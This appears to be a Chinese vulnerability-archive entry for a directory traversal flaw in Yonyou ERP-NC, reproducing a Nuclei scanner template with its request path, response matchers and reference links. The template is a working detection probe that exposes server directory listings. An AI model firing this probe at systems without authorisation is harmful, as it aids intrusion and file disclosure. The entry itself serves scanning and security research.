---
title: 'erp-nc-directory-traversal: ERP-NC - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: ''
product: ERP NC
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/yonyou/erp-nc-directory-traversal.yaml
biupoc_url: https://poc.biu.life/ti/DtVanOawulY7zfrY37JA4-B11YdCS8TgpqjLOMdD8bnNDhrX-n9SuH1_zmNqHtg6BbUdELw8VWvD9XYclFODNmaIakwqC1flCRi7KEWt1ajd
references:
- https://www.cnblogs.com/pursue-security/p/17684954.html
- https://stack.chaitin.com/poc/detail/497
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/erp-nc-directory-traversal.yaml
- https://disk.scan.cm/All_wiki/%E4%BD%A9%E5%A5%87PeiQi-WIKI-POC-2021-7-20%E6%BC%8F%E6%B4%9E%E5%BA%93/PeiQi_Wiki/OA%E4%BA%A7%E5%93%81%E6%BC%8F%E6%B4%9E/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BERP-NC%20%E7%9B%AE%E5%BD%95%E9%81%8D%E5%8E%86%E6%BC%8F%E6%B4%9E.md
- https://github.com/StarCrossPortal/scalpel/wiki
- https://www.greynoise.io/resources/noiseletter-february-2026
- https://www.hillstonenet.com/subscription-security-services/waf-update-service/1_2_30.html
---

# erp-nc-directory-traversal: ERP-NC - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/DtVanOawulY7zfrY37JA4-B11YdCS8TgpqjLOMdD8bnNDhrX-n9SuH1_zmNqHtg6BbUdELw8VWvD9XYclFODNmaIakwqC1flCRi7KEWt1ajd) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：ERP NC
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

ERP-NC is vulnerable to local file inclusion.

## PoC

```yaml
id: erp-nc-directory-traversal

info:
  name: ERP-NC - Local File Inclusion
  author: pikpikcu
  severity: high
  description: ERP-NC is vulnerable to local file inclusion.
  reference:
    - https://mp.weixin.qq.com/s/wH5luLISE_G381W2ssv93g
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-22,CWE-73
  metadata:
    max-request: 1
  tags: lfi,erp-nc,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/NCFindWeb?service=IPreAlertConfigService&filename="

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "Client"
          - "ncwslogin.jsp"
          - "admin.jsp"
        part: body
        condition: and

      - type: status
        status:
          - 200
# digest: 490a0046304402203673dab8d62ef3d942709e430d77e785fcd6e5c703a9b086a6545e600193ff87022066a6de056281c6b0ca93b339a70fda3711d9e9486ccc46d12642067c0c97a8a0:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_erp-nc-directory-traversal-erp-nc-local-file-inclusion.yaml`](../../pocs/2025/2025_erp-nc-directory-traversal-erp-nc-local-file-inclusion.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/yonyou/erp-nc-directory-traversal.yaml
- https://www.cnblogs.com/pursue-security/p/17684954.html
- https://stack.chaitin.com/poc/detail/497
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/erp-nc-directory-traversal.yaml
- https://disk.scan.cm/All_wiki/%E4%BD%A9%E5%A5%87PeiQi-WIKI-POC-2021-7-20%E6%BC%8F%E6%B4%9E%E5%BA%93/PeiQi_Wiki/OA%E4%BA%A7%E5%93%81%E6%BC%8F%E6%B4%9E/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BERP-NC%20%E7%9B%AE%E5%BD%95%E9%81%8D%E5%8E%86%E6%BC%8F%E6%B4%9E.md
- https://github.com/StarCrossPortal/scalpel/wiki
- https://www.greynoise.io/resources/noiseletter-february-2026
- https://www.hillstonenet.com/subscription-security-services/waf-update-service/1_2_30.html
